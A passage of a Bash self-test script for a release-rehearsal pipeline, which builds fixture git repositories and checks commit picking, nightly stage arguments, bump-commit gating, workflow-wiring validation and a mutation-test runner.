    local r1='{"id":902,"head_branch":"build-0.76.0","created_at":"2026-12-01T10:00:00Z","conclusion":"success","run_attempt":1}'
    local j_ok='{"total_count":1,"jobs":[{"name":"clean-room","status":"completed","conclusion":"success"}]}'
    bse build_streak_empty_api_runs_is_cold_start 1 "cold start, no build-* tag has a passed clean-room" '{"workflow_runs":[]}' '{"total_count":0,"jobs":[]}'
    bse build_streak_bad_api_body_not_cached 2 "the build runs read is not a workflow_runs list" '{"not_runs":[]}' "$j_ok" build-runs.etag
    bse build_streak_running_from_api_is_not_measured 2 "not_measured: build-0.76.0 clean-room has no result yet" '{"workflow_runs":[{"id":908,"head_branch":"build-0.76.0","created_at":"2026-12-01T10:00:00Z","conclusion":null,"run_attempt":1}]}' "$j_ok"
    bse build_streak_missing_clean_room_job_is_not_measured 2 "not_measured: build-0.76.0 clean-room has no result yet" "{\"workflow_runs\":[$r1]}" '{"total_count":1,"jobs":[{"name":"build","status":"completed","conclusion":"success"}]}'
    bse build_streak_failed_clean_room_job_is_not_ready 1 "build-0.76.0 clean-room was failure (streak=0 need=1)" "{\"workflow_runs\":[$r1]}" '{"total_count":1,"jobs":[{"name":"clean-room","status":"completed","conclusion":"failure"}]}'
    bse build_streak_retried_green_is_not_ready 1 "build-0.76.0 clean-room was failure (streak=0 need=1)" '{"workflow_runs":[{"id":904,"head_branch":"build-0.76.0","created_at":"2026-12-01T10:00:00Z","conclusion":"success","run_attempt":2}]}' "$j_ok"
    bse build_streak_duplicate_tag_from_api_is_not_measured 2 "duplicate tag build-0.76.0" "{\"workflow_runs\":[$r1,{\"id\":906,\"head_branch\":\"build-0.76.0\",\"created_at\":\"2026-11-30T10:00:00Z\",\"conclusion\":\"failure\",\"run_attempt\":1}]}" "$j_ok"
    bse build_streak_truncated_jobs_is_not_measured 2 "jobs list truncated" "{\"workflow_runs\":[$r1]}" '{"total_count":101,"jobs":[{"name":"clean-room","status":"completed","conclusion":"success"}]}' build-jobs/902.1.json
    printf '  %s build-streak rows\n' "$((pass + fail - p0))"
}

# --pick-c on a fixture origin: main is m0..m5 on its first parents, with a side commit s1 merged at m2 and dated after
# m1, and each row writes the evidence branch it needs. A full clone fetches from it; measured-cpu's lines are planted
# in place of the infra read, except in the last read row, which runs the real release_lanes.sh with no token.
selftest_pick() {
    local p="$tmp/pick" p0=$((pass + fail)) o e rc t m0 m1 s1 m2 m3 m4 m5 idxa cpua
    pg() { git -C "$p/origin.git" -c user.name=t -c user.email=t@invalid "$@"; }
    mkdir -p "$p" && git init -q --bare "$p/origin.git" && t=$(pg mktree < /dev/null) || return 2
    cm() { # cm DATE MSG PARENT... -> a commit of the empty tree, dated DATE (epoch seconds)
        local d=$1 m=$2 x a=(); shift 2
        for x in "$@"; do a+=(-p "$x"); done
        GIT_COMMITTER_DATE="@$d +0000" GIT_AUTHOR_DATE="@$d +0000" pg commit-tree "$t" -m "$m" "${a[@]}"
    }
    m0=$(cm 100 m0) && m1=$(cm 200 m1 "$m0") && s1=$(cm 300 s1 "$m0") && m2=$(cm 400 m2 "$m1" "$s1") \
        && m3=$(cm 500 m3 "$m2") && m4=$(cm 600 m4 "$m3") && m5=$(cm 700 m5 "$m4") || return 2
    pg update-ref refs/heads/main "$m5" && pg symbolic-ref HEAD refs/heads/main || return 2
    git clone -q -- "$p/origin.git" "$p/clone" 2>/dev/null || return 2
    ev() { # ev INDEX SHA:STATE... -> origin's evidence branch: models-crux/INDEX (none when INDEX is -) and one bundle per
        local i=$1 b v tb l mc root c # SHA:STATE, models-crux/<SHA>/verdict saying state=STATE
        shift
        l=""
        if [ "$i" != - ]; then i=$(printf '%s' "$i" | pg hash-object -w --stdin) || return 2; l=$(printf '100644 blob %s\tINDEX' "$i"); fi
        for b in "$@"; do
            v=$(printf 'state=%s\nreason=fixture\n' "${b#*:}" | pg hash-object -w --stdin) || return 2
            tb=$(printf '100644 blob %s\tverdict\n' "$v" | pg mktree) || return 2
            l="$l${l:+$'\n'}$(printf '040000 tree %s\t%s' "$tb" "${b%%:*}")"
        done
        mc=$(printf '%s\n' "$l" | sed '/^$/d' | pg mktree) && root=$(printf '040000 tree %s\t%s\n' "$mc" models-crux | pg mktree) \
            && c=$(pg commit-tree "$root" -m evidence) && pg update-ref refs/heads/nightly-evidence "$c"
    }
    pk() { # pk NAME WANT_RC WANT_STDOUT WANT_STDERR [ARG...] -- pick_c on the clone, measured-cpu answering CPU, rc CPU_RC
        local name=$1 wrc=$2 wout=$3 werr=$4; shift 4
        rc=0; o=$( cpu_measured() { [ -z "${CPU:-}" ] || printf '%s\n' "$CPU"; return "${CPU_RC:-0}"; }
                   pick_c --repo "$p/clone" --cache "$p/cache" "$@" 2> "$p/err" ) || rc=$?
        e=$(cat -- "$p/err")
        if [ "$rc" = "$wrc" ] && [ "$o" = "$wout" ] && [[ $e == *"$werr"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-48s rc=%s (want %s) out=%s err=%s\n' "$name" "$rc" "$wrc" "${o:0:41}" "$(printf '%s' "$e" | tail -n 2 | tr '\n' '|' | cut -c1-200)"; fail=$((fail + 1)); fi
    }
    idxa=$(printf '%s not_measured\n%s red\n%s green\n%s green\n' "$m5" "$m3" "$s1" "$m1")
    cpua=$(printf '%s\tgreen\t11\n%s\tred\t12\n%s\tgreen\t13\n%s\tgreen\t14\n%s\tred\t15\n' "$m5" "$m4" "$s1" "$m2" "$m1")
    ev "$idxa" "$m5:not_measured" "$m3:red" "$s1:green" "$m1:green" || return 2
    CPU=$cpua pk c_is_the_newest_first_parent_commit_both_measured 0 "$m1" "pick: C $m1 (main~4): models-crux green, cleanroom-cpu red run 15"
    CPU=$cpua PICK_DEPTH=4 pk the_walk_is_bounded 2 "" "no commit in main's newest 4 first-parent commits was measured by both"
    ev "$m5 red" "$m5:red" || return 2
    CPU=$(printf '%s\tgreen\t21' "$m5") pk a_red_models_bundle_on_the_head_is_c 0 "$m5" "pick: C $m5 (main~0): models-crux red, cleanroom-cpu green run 21"
    ev "$m1 green" || return 2
    CPU=$cpua pk a_measured_line_with_no_bundle_is_not_measured 2 "" "INDEX says green for $m1, and its bundle's verdict says nothing"
    ev "$m1 green" "$m1:red" || return 2
    CPU=$cpua pk a_bundle_that_says_otherwise_is_not_measured 2 "" "INDEX says green for $m1, and its bundle's verdict says red"
    ev "$(printf '%s green\n%s pass' "$m1" "$m3")" "$m1:green" "$m3:red" || return 2
    CPU=$cpua pk an_index_line_out_of_format_is_not_measured 2 "" "INDEX line 2 is not '<40-hex> green|red|not_measured': $m3 pass"
    ev "$(printf '%s green\n%s red' "$m1" "$m1")" "$m1:green" || return 2
    CPU=$cpua pk two_index_lines_for_a_commit_are_not_measured 2 "" "INDEX has two lines for $m1"
    ev - "$m1:green" || return 2
    CPU=$cpua pk no_index_is_not_measured 2 "" "nightly-evidence has no blob models-crux/INDEX"
    ev "$idxa" "$m5:not_measured" "$m3:red" "$s1:green" "$m1:green" || return 2
    CPU=$cpua CPU_RC=2 pk a_not_measured_cpu_read_is_not_measured 2 "" "cleanroom-cpu: release_lanes.sh measured-cpu read nothing"
    CPU=$(printf '%s green 14' "$m1") pk a_cpu_line_out_of_format_is_not_measured 2 "" "measured-cpu printed a line that is not 'sha TAB green|red TAB run': $m1 green 14"
    CPU=$cpua pk an_unreachable_remote_is_not_measured 2 "" "main was not fetched from nowhere" --remote nowhere
    pg update-ref -d refs/heads/nightly-evidence || return 2
    CPU=$cpua pk an_evidence_branch_gone_is_not_read_from_an_old_fetch 2 "" "nightly-evidence was not fetched from origin"
    ev "$idxa" "$m5:not_measured" "$m3:red" "$s1:green" "$m1:green" || return 2
    git clone -q -- "$p/origin.git" "$p/shallow" 2>/dev/null && printf '%s\n' "$m3" > "$p/shallow/.git/shallow" || return 2
    CPU=$cpua pk a_shallow_clone_is_not_measured 2 "" "is not a full clone (shallow, or no git)" --repo "$p/shallow"
    rc=0; o=$( unset INFRA_TOKEN; pick_c --repo "$p/clone" --cache "$p/cache" 2>&1 ) || rc=$?
    if [ "$rc" = 2 ] && [[ $o == *"not_measured: no infra read token (INFRA_ACTIONS_READ)"* ]]; then pass=$((pass + 1))
    else printf '  BROKE %-48s rc=%s (want 2): %s\n' the_cpu_side_is_release_lanes_measured_cpu "$rc" "$(printf '%s' "$o" | tail -n 2 | tr '\n' '|')"; fail=$((fail + 1)); fi
    rc=0; o=$( pick_c --repo "$p/clone" 2>&1 ) || rc=$?
    if [ "$rc" = 3 ] && [[ $o == *"--pick-c needs --cache DIR"* ]]; then pass=$((pass + 1))
    else printf '  BROKE %-48s rc=%s (want 3): %s\n' a_pick_without_a_cache_is_a_caller_error "$rc" "$o"; fail=$((fail + 1)); fi
    # #5062: main merges ~34 first-parent commits a day, so the night's C is often 60+ commits back by the morning the
    # rehearsal reads it. C 70 merges back is still in the walk (the old 60 refused it).
    local h=$m5 n
    for n in $(seq 1 70); do h=$(cm $((700 + n)) "n$n" "$h") || return 2; done
    pg update-ref refs/heads/main "$h" || return 2
    ev "$(printf '%s green\n' "$m5")" "$m5:green" || return 2
    CPU=$(printf '%s\tgreen\t31' "$m5") pk a_c_seventy_merges_back_is_in_the_walk 0 "$m5" "pick: C $m5 (main~70): models-crux green, cleanroom-cpu green run 31"
    printf '  %s pick rows\n' "$((pass + fail - p0))"
}

# The night hands its train C and its own run: run_night --stages lanes on a fixture source whose nightly_train.sh prints
# its arguments. The lanes stage passes --commit C always, and --in-run RUN only when the night has a run.
selftest_lanes_argv() {
    local g="$tmp/ln" p0=$((pass + fail)) k=0 c b rl sc rt o rc
    lg() { git -C "$g" -c user.name=t -c user.email=t@invalid "$@"; }
    mkdir -p "$g" && git init -q "$g" || return 2
    printf '%s\n' "printf 'arg %s\\n' \"\$@\"" > "$tmp/ln-train.sh" || return 2
    b=$(lg hash-object -w -- "$tmp/ln-train.sh") \
        && rl=$(printf '100644 blob %s\tnightly_train.sh\n100644 blob %s\tt2_preflight.sh\n' "$b" "$b" | lg mktree) \
        && sc=$(printf '040000 tree %s\trelease\n' "$rl" | lg mktree) && rt=$(printf '040000 tree %s\tscripts\n' "$sc" | lg mktree) \
        && c=$(lg commit-tree "$rt" -m lanes) && lg update-ref refs/heads/main "$c" && lg symbolic-ref HEAD refs/heads/main || return 2
    la() { # la NAME RUN -- the lanes stage's arguments, with --in-run RUN when RUN is set
        local name=$1 run=$2 st want got
        k=$((k + 1)); st="$tmp/ln-night$k"
        o=$( run_night --state "$st" --source "$g" --commit "$c" --version 9.9.9 --stages lanes ${run:+--in-run "$run"} 2>&1 )
        st=$(realpath -- "$st") || st="$tmp/ln-night$k"
        want="--out $st/train --commit $c${run:+ --in-run $run} "
        got=$(sed -n 's/^arg //p' "$st/logs/lanes.log" 2>/dev/null | tr '\n' ' ')
        if [ "$got" = "$want" ]; then pass=$((pass + 1))
        else printf '  BROKE %-48s got "%s" want "%s": %s\n' "$name" "$got" "$want" "$(printf '%s' "$o" | tail -n 2 | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    la the_lanes_stage_reads_c_in_the_nights_run 4242
    la the_lanes_stage_without_a_run_reads_c ""
    # #5082: T-2 judges the night's C too, never main's head when the stage starts (the bump is then cut there)
    o=$( run_night --state "$tmp/ln-t2" --source "$g" --commit "$c" --version 9.9.9 --stages t2 2>&1 )
    got=$(sed -n 's/^arg //p' "$(realpath -- "$tmp/ln-t2" 2>/dev/null)/logs/t2.log" 2>/dev/null | tr '\n' ' ')
    if [ "$got" = "9.9.9 --commit $c " ]; then pass=$((pass + 1))
    else printf '  BROKE %-48s got "%s" want "%s": %s\n' the_t2_stage_judges_c "$got" "9.9.9 --commit $c " "$(printf '%s' "$o" | tail -n 2 | tr '\n' '|')"; fail=$((fail + 1)); fi
    rc=0; o=$( run_night --state "$tmp/ln-bad" --source "$g" --commit "$c" --version 9.9.9 --stages lanes --in-run 12x 2>&1 ) || rc=$?
    if [ "$rc" = 3 ] && [[ $o == *"--in-run must be a run id"* ]] && [ ! -e "$tmp/ln-bad" ]; then pass=$((pass + 1))
    else printf '  BROKE %-48s rc=%s (want 3): %s\n' an_in_run_that_is_not_a_run_id_is_a_caller_error "$rc" "$o"; fail=$((fail + 1)); fi
    printf '  %s night rows\n' "$((pass + fail - p0))"
}

# #5060: a red planted AFTER C -- in the bump commit, the only commit past C a rehearsal holds -- is seen by the
# release steps, because they run on the bump commit and not on C. Two nights over one fixture source at C whose
# stub release scripts cut and ship a bump; one plants a RED file in it. The stub autopilot.sh reads the release
# commit as the steps do (RELEASE_REHEARSAL_MC, origin's main, the bump worktree) and stops on RED there. The
# planted night's steps must stop on the bump commit and the judge must name them; the unplanted twin's steps
# must pass on the same kind of commit, so a step that never ran, or ran on C, cannot read as the falsifier.
selftest_after_c() {
    local g="$tmp/ac" p0=$((pass + fail)) c o
    mkdir -p "$g/scripts/release" && git -c init.defaultBranch=main init -q "$g" || return 2
    printf '%s\n' 'exit 0' > "$g/scripts/release/nightly_train.sh"
    printf '%s\n' 'exit 0' > "$g/scripts/release/t2_preflight.sh"
    cat > "$g/scripts/release/prepare_bump.sh" <<'FX'
if [ "${2:-}" = --ship ]; then
    cd "$RELEASE_AP/bump" || exit 2
    [ -z "${FX_PLANT:-}" ] || printf 'planted after C\n' > RED
    git add -A && git commit -q -m "release: $1" -m 'Author-Cop: aprender-cop-agy' || exit 1
    echo "shipped $(git rev-parse HEAD)"
else
    git worktree add -q --detach "$RELEASE_AP/bump" "$RELEASE_REHEARSAL_C" || exit 1
    printf '%s\n' '<!-- one-paragraph summary of the train: EDIT BEFORE --ship -->' > "$RELEASE_AP/bump/CHANGELOG.md"
fi
FX
    cat > "$g/scripts/release/autopilot.sh" <<'FX'
step=$3
git fetch -q origin || exit 2
m=$(git rev-parse origin/main) && b=$(git -C "$RELEASE_AP/bump" rev-parse HEAD) || exit 2
[ -n "${RELEASE_REHEARSAL_MC:-}" ] && [ "$m" = "$RELEASE_REHEARSAL_MC" ] && [ "$b" = "$m" ] \
    || { echo "STOP $step: not on the release commit (MC=${RELEASE_REHEARSAL_MC:-unset} main=$m bump=$b)"; exit 1; }
if git cat-file -e "$m:RED" 2>/dev/null; then echo "STOP $step: red on the release commit $m"; exit 1; fi
echo "ok $step on $m"
FX
    git -C "$g" add -A && git -C "$g" -c user.name=t -c user.email=t@invalid -c commit.gpgsign=false -c core.hooksPath=/dev/null \
        commit -q -m C && c=$(git -C "$g" rev-parse HEAD) || return 2
    ac() { # ac NAME PLANT WANT_RC -- the release steps' rows of one night: WANT_RC each, all on the bump commit on C
        local name=$1 plant=$2 wrc=$3 st="$tmp/ac-$1" s row bad="" bc
        o=$( FX_PLANT="$plant" run_night --state "$st" --source "$g" --commit "$c" --version 9.9.9 \
            --stages bump,summary,ship,ap:dogfood,ap:models,ap:tag 2>&1 )
        st=$(realpath -- "$st") || st="$tmp/ac-$1"
        bc=$(cat -- "$st/bump.commit" 2>/dev/null)
        [ -n "$bc" ] && [ "$bc" != "$c" ] && [ "$(cat -- "$st/bump.parent" 2>/dev/null)" = "$c" ] || bad="no bump commit on C;"
        row=$(awk -F'\t' '$1 == "ship" { print $2 }' "$st/stages.tsv" 2>/dev/null); [ "$row" = 0 ] || bad="$bad ship rc=${row:-none};"
        for s in ap:dogfood ap:models ap:tag; do
            row=$(awk -F'\t' -v s="$s" '$1 == s { print $2 "@" $3 }' "$st/stages.tsv" 2>/dev/null)
            [ "$row" = "$wrc@$bc" ] || bad="$bad $s=${row:-none};"
            if [ "$wrc" != 0 ]; then
                grep -q "^RED   stage $s " <<< "$o" && grep -q "STOP ${s#ap:}: red on the release commit $bc" "$st/logs/${s/:/_}.log" \
                    || bad="$bad $s not named red on $bc;"
            fi
        done
        if [ -z "$bad" ]; then pass=$((pass + 1))
        else printf '  BROKE %-48s %s %s\n' "$name" "$bad" "$(printf '%s' "$o" | grep -m 3 '^RED' | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    ac a_red_planted_after_c_stops_the_release_steps 1 1
    ac the_same_night_unplanted_passes_them_on_the_bump_commit "" 0
    printf '  %s after-c rows\n' "$((pass + fail - p0))"
}

# The rehearsal workflow against the train that reads its run: the real pair is wired, and each miswiring is refused
# for its own reason.
selftest_wiring() {
    local p0=$((pass + fail)) o
    wrow() { # wrow NAME wf|train NEEDLE SED [TRAIN_SED] -> wiring() refuses the pair with SED applied to that one file
             # (and TRAIN_SED to the train, beside a wf edit), naming NEEDLE; a NEEDLE of - says it accepts the pair
        local w=$REHEARSAL_WF t=$TRAIN_SCRIPT src out
        if [ "$2" = wf ]; then src=$w; out=$tmp/wr.yml; w=$out; else src=$t; out=$tmp/wr-train.sh; t=$out; fi
        sed -e "$4" "$src" > "$out" 2>/dev/null
        if [ -n "${5:-}" ]; then t=$tmp/wr-train.sh; sed -e "$5" "$TRAIN_SCRIPT" > "$t"; fi
        if cmp -s "$src" "$out" || { [ -n "${5:-}" ] && cmp -s "$TRAIN_SCRIPT" "$t"; }; then printf '  BROKE %-48s the fixture edit changed nothing\n' "$1"; fail=$((fail + 1))
        elif [ "$3" = - ]; then
            if o=$(wiring "$w" "$t"); then pass=$((pass + 1)); else printf '  BROKE %-48s refused: %s\n' "$1" "$o"; fail=$((fail + 1)); fi
        elif o=$(wiring "$w" "$t"); then printf '  BROKE %-48s accepted: %s\n' "$1" "$o"; fail=$((fail + 1))
        elif [[ $o != *"$3"* ]]; then printf '  BROKE %-48s refused, but not for %s: %s\n' "$1" "$3" "$o"; fail=$((fail + 1))
        else pass=$((pass + 1)); fi
    }
    if o=$(wiring "$REHEARSAL_WF" "$TRAIN_SCRIPT"); then pass=$((pass + 1))
    else printf '  BROKE %-48s %s\n' the_rehearsal_workflow_is_wired_as_its_train_reads_it "$o"; fail=$((fail + 1)); fi
    # a range opened by a job's key ends at the next job's: mb is the rehearsal's models job, pb the lanes' pick, and gb and
    # db the first and the last inline lane
    local mb='/^  rehearsal-models:$/,/^  [a-z]/' pb='/^  pick:$/,/^  [a-z]/' gb='/^  cleanroom-gpu:$/,/^  [a-z]/' db='/^  publish-dryrun:$/,/^  [a-z]/'
    wrow a_renamed_models_job_is_refused wf 'models(name)' "${mb}s/^    name: models\$/    name: models-crux/"
    wrow a_second_models_job_with_a_relayed_step_is_refused wf 'models(name)' '/^  models:$/,/^  [a-z]/s/^      - name: The models lane verdict$/      - name: Relayed the models-crux bundle of C/'
    wrow a_job_name_with_a_comment_is_read wf - "${gb}s/^    name: cleanroom-gpu\$/&   # the train reads this name/"
    wrow a_renamed_lane_is_refused wf 'cleanroom-gpu(name)' "${gb}s/^    name: cleanroom-gpu\$/    name: cleanroom/"
    wrow a_renamed_last_lane_is_refused wf 'publish-dryrun(name)' "${db}s/^    name: publish-dryrun\$/    name: dryrun/"
    wrow a_second_job_named_as_a_lane_is_refused wf 'publish-dryrun(name)' 's/^    name: rehearse$/    name: publish-dryrun/'
    wrow a_lane_judging_jobs_of_a_caller_is_refused wf 'lanes(caller)' "s/^          LANES_CALLER: .*\$/          LANES_CALLER: lanes/"
    wrow lanes_picked_at_another_ref_are_refused wf 'lanes(ref-C)' "${pb}s/^          REF: .*\$/          REF: ''/"
    wrow lanes_picked_before_the_rehearsals_pick_are_refused wf 'lanes(pick-needs)' "${pb}s/^    needs: \\[rehearsal-pick\\]\$/    needs: [changes]/"
    wrow lanes_picked_without_the_ref_are_refused wf 'lanes(pick)' 's/lanes_pick_c\.sh c "\$GITHUB_REPOSITORY" "\$REF" /lanes_pick_c.sh c "$GITHUB_REPOSITORY" "" /'
    wrow a_rehearsal_that_picks_no_c_is_refused wf 'pick(run)' 's/rehearse\.sh --pick-c /rehearse.sh --streak /'
    wrow a_lane_that_does_not_wait_for_its_pick_is_refused wf 'publish-dryrun(needs)' "${db}s/^    needs: .*\$/    needs: [measure-publish-dryrun]/"
    wrow a_lane_that_does_not_wait_for_its_measure_is_refused wf 'publish-dryrun(needs)' "${db}s/^    needs: .*\$/    needs: [pick]/"
    wrow a_lane_checkout_of_another_commit_is_refused wf 'publish-dryrun(checkout-at-C)' "${db}s/^          ref: .*\$/          ref: main/"
    wrow a_lane_assert_under_another_name_is_refused wf 'publish-dryrun(assert)' "${db}s/^      - name: Assert HEAD is /      - name: Assert head is /"
    wrow a_lane_assert_that_asserts_nothing_is_refused wf 'publish-dryrun(assert)' "${db}s/^        run: bash scripts\\/release\\/release_lanes\\.sh assert-head .*\$/        run: true/"
    wrow a_lane_assert_of_another_commit_is_refused wf 'publish-dryrun(assert-C)' "${db}s/^          REF: .*\$/          REF: \${{ github.sha }}/"
    wrow a_lane_on_another_lanes_verdict_is_refused wf 'publish-dryrun(verdict)' "${db}s/^      VERDICT: .*\$/      VERDICT: \${{ needs.measure-cleanroom-gpu.outputs.verdict }}/"
    wrow a_lane_that_succeeds_on_red_is_refused wf 'publish-dryrun(green-only)' "${db}s/^      - run: test \"\\\$VERDICT\" = green\$/      - run: test -n \"\$VERDICT\"/"
    wrow a_lane_that_may_fail_quietly_is_refused wf 'publish-dryrun(continue-on-error)' "${db}s/^    timeout-minutes: .*\$/&\\n    continue-on-error: true/"
    wrow a_job_of_its_own_named_as_a_lane_is_refused wf 'lanes(prefix:rehearse' 's/^    name: rehearse$/    name: lanes \/ rehearse/'
    wrow a_job_named_under_the_trains_own_caller_is_refused wf 'lane(prefix:rehearse' 's/^    name: rehearse$/    name: lane \/ rehearse/' 's/^INRUN_CALLER="lanes"$/INRUN_CALLER="lane"/'
    wrow a_renamed_relayed_step_is_refused wf 'models(relayed)' 's/^      - name: Relayed the models-crux bundle of /      - name: Relayed the bundle of /'
    wrow a_renamed_models_assert_is_refused wf 'models(assert)' "${mb}s/^      - name: Assert HEAD is /      - name: Assert head is /"
    wrow a_models_assert_that_asserts_nothing_is_refused wf 'models(assert)' "${mb}"'s/\[ "\$h" = "\$C" \] ||/true ||/'
    wrow a_relayed_step_run_on_no_bundle_is_refused wf 'models(relayed-if)' "/^      - name: Relayed/,/^      - /s/^        if: steps\\.relay\\.outputs\\.bundle != ''\$/        if: always()/"
    wrow a_relayed_step_passing_any_state_is_refused wf 'models(relayed-state)' 's/case "\$STATE" in green|red) ;;/case "$STATE" in *) ;;/'
    wrow a_models_job_that_succeeds_on_red_is_refused wf 'models(green-only)' 's/\[ "\$STATE" = green \] || {/[ -n "$STATE" ] || {/'
    wrow a_relay_that_may_fail_quietly_is_refused wf 'models(continue-on-error)' "${mb}"'s/^        id: relay$/&\n        continue-on-error: true/'
    wrow a_relay_of_the_ladder_is_refused wf 'models(relay)' "${mb}"'s/--measure crux$/--measure ladder/'
    wrow a_relay_step_under_another_id_is_refused wf 'models(relay)' "${mb}"'s/^        id: relay$/        id: crux/'
    wrow a_models_job_on_another_c_is_refused wf 'models(C)' "${mb}"'s/^      C: \${{ needs\.rehearsal-pick\.outputs\.c }}$/      C: ${{ github.sha }}/'
    wrow a_models_checkout_of_another_commit_is_refused wf 'models(checkout-at-C)' "${mb}"'s/^          ref: \${{ needs\.rehearsal-pick\.outputs\.c }}$/          ref: ${{ github.sha }}/'
    wrow a_models_job_that_does_not_wait_for_the_pick_is_refused wf 'models(needs)' "${mb}"'s/^    needs: rehearsal-pick$/    needs: pick/'
    wrow a_night_that_does_not_wait_for_models_is_refused wf 'rehearse(needs)' '/^  rehearse:$/,$s/^\(    needs: .*\), rehearsal-models\]$/\1]/'
    wrow a_night_that_does_not_wait_for_a_lane_is_refused wf 'rehearse(needs)' '/^  rehearse:$/,$s/^\(    needs: .*\), publish-dryrun,/\1,/'
    wrow a_night_that_does_not_wait_for_the_pick_is_refused wf 'rehearse(needs)' '/^  rehearse:$/,$s/^    needs: \[rehearsal-pick, /    needs: [/'
    wrow a_night_on_another_c_is_refused wf 'rehearse(C)' '/^  rehearse:$/,$s/^      C: \${{ needs\.rehearsal-pick\.outputs\.c }}$/      C: ${{ github.sha }}/'
    wrow a_night_without_the_crux_dir_is_refused wf 'rehearse(crux-dir)' 's/^          RELEASE_REHEARSAL_CRUX_DIR: /          RELEASE_REHEARSAL_X: /'
    wrow a_models_job_not_handing_its_bundle_is_refused wf 'rehearse(crux-bundle)' "${mb}"'s/name: models-crux-relayed/name: models-crux-other/'
    wrow a_night_not_taking_the_bundle_is_refused wf 'rehearse(crux-take)' '/^  rehearse:$/,$s/name: models-crux-relayed/name: models-crux-other/'
    wrow a_night_without_its_own_run_is_refused wf 'rehearse(in-run)' 's/ --in-run "\$GITHUB_RUN_ID"//'
    wrow a_train_reading_another_workflow_is_refused train 'train(INRUN_FROM=' 's#^INRUN_FROM="\.github/workflows/nightly\.yml"$#INRUN_FROM=".github/workflows/x.yml"#'
    wrow a_train_reading_lanes_of_another_workflow_is_refused train 'train(INRUN_WF=' 's#^INRUN_WF="\.github/workflows/nightly\.yml"$#INRUN_WF=".github/workflows/x.yml"#'
    wrow a_train_reading_another_lane_is_refused train 'clean-gpu(name)' 's/^INRUN_INLINE_LANES="cleanroom-gpu|/INRUN_INLINE_LANES="clean-gpu|/'
    wrow a_train_naming_no_caller_is_refused train 'names no INRUN' 's/^INRUN_CALLER="lanes"$/INRUN_CALLER=lanes/'
    wrow a_train_naming_no_lanes_is_refused train 'names no INRUN' 's/^INRUN_INLINE_LANES=".*"$/INRUN_INLINE_LANES=/'
    wrow a_train_reading_another_models_job_is_refused train 'models-crux(name)' 's/^INRUN_MODELS="models"$/INRUN_MODELS="models-crux"/'
    wrow a_train_capturing_another_night_commit_is_refused train 'gate(night-commit)' 's/capture("^night commit (?<s>/capture("^night sha (?<s>/'
    wrow a_train_capturing_another_assert_is_refused train 'models(assert)' 's/capture("^Assert HEAD is (?<s>/capture("^Asserted (?<s>/'
    wrow a_train_capturing_another_relay_is_refused train 'models(relayed)' 's/capture("^Relayed the models-crux bundle of (?<s>/capture("^Relayed models-crux of (?<s>/'
    wrow a_second_job_named_models_is_refused wf 'models(name)' 's/^    name: rehearse$/    name: models/'
    wrow a_workflow_that_runs_no_night_is_refused wf 'night(run)' 's/bash scripts\/release\/rehearse\.sh --run /bash scripts\/release\/rehearse.sh --judge /'
    wrow a_workflow_without_gate_is_refused wf 'gate(run)' 's/nightly_manifest\.py gate /nightly_manifest.py other /'
    wrow a_gate_without_night_commit_step_is_refused wf 'gate(night-commit)' 's/^      - name: night commit \${{ steps\.gate\.outputs\.sha }}$/      - name: night sha ${{ steps.gate.outputs.sha }}/'
    wrow a_gate_night_commit_without_if_is_refused wf 'gate(night-commit-if)' "s/^        if: steps\\.gate\\.outputs\\.decision == 'build' || steps\\.gate\\.outputs\\.decision == 'reused'\$/        if: always()/"
    wrow a_workflow_without_night_c_is_refused wf 'night-c(run)' 's/LANES_NIGHT_ONLY=1 bash scripts\/release\/lanes_pick_c\.sh /LANES_NIGHT_ONLY=0 bash scripts\/release\/lanes_pick_c.sh /'
    wrow a_night_c_without_night_commit_step_is_refused wf 'night-c(night-commit)' 's/^      - name: night commit \${{ steps\.c\.outputs\.c }}$/      - name: night sha ${{ steps.c.outputs.c }}/'
    wrow a_train_with_two_captures_is_refused train 'step-name captures, not 3' 's/capture("^Relayed the models-crux bundle of (?<s>\[0-9a-f\]{40})\$")/test("^Relayed")/'
    wrow a_lanes_read_capturing_another_assert_is_refused train '4 distinct step-name captures' '/^lanes_run() {/,/^}$/s/capture("^Assert HEAD is (?<s>/capture("^Asserted (?<s>/'
    wrow a_lanes_read_capturing_another_night_commit_is_refused train '4 distinct step-name captures' '/^lanes_run() {/,/^}$/s/capture("^night commit (?<s>/capture("^night sha (?<s>/'
    wrow a_train_naming_no_models_job_is_refused train 'names no INRUN' 's/^INRUN_MODELS="models"$/INRUN_MODELS=models/'
    if o=$(wiring "$tmp/no-such.yml" "$TRAIN_SCRIPT" 2>&1); then printf '  BROKE %-48s accepted: %s\n' a_missing_workflow_is_refused "$o"; fail=$((fail + 1))
    elif [[ $o == *"no-such.yml is missing"* ]]; then pass=$((pass + 1)); else printf '  BROKE %-48s %s\n' a_missing_workflow_is_refused "$o"; fail=$((fail + 1)); fi
    if o=$(wiring "$REHEARSAL_WF" "$tmp/no-such.sh" 2>&1); then printf '  BROKE %-48s accepted: %s\n' a_missing_train_is_refused "$o"; fail=$((fail + 1))
    elif [[ $o == *"no-such.sh is missing"* ]]; then pass=$((pass + 1)); else printf '  BROKE %-48s %s\n' a_missing_train_is_refused "$o"; fail=$((fail + 1)); fi
    printf '  %s wiring rows\n' "$((pass + fail - p0))"
}

# The mutants' own runner: where a mutant's table ends, what counts as a kill, and no mutant left without an answer.
selftest_runner() {
    local ans="$tmp/mr" p0=$((pass + fail)) o rc
    mkdir -p "$ans" && printf '  ok    a killed\n' > "$ans/1" && printf '  ok    b killed\n' > "$ans/2" || return 2
    mr() { # mr NAME WANT_RC WANT_IN_OUT CMD...
        local name=$1 wrc=$2 want=$3; shift 3
        rc=0; o=$("$@") || rc=$?
        if [ "$rc" = "$wrc" ] && [[ $o == *"$want"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-48s rc=%s (want %s): %s\n' "$name" "$rc" "$wrc" "$(printf '%s' "$o" | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    fb() { first_broke_ends; printf '  BROKE one\n'; echo went-on; }
    fbs() { first_broke_ends; o=$(printf '  BROKE deeper\n'; echo and-on); echo "$o"; }
    fbo() { o=$(fb) && return 3; printf '<%s>' "$o"; }
    mr a_mutant_table_ends_at_its_first_broken_row 0 '<  BROKE one>' fbo
    mr a_broken_line_in_a_subshell_ends_nothing 0 and-on fbs
    mr a_green_table_is_a_survivor 0 'BROKE m                                        SURVIVED' mutant_verdict m 0 '  BROKE one'
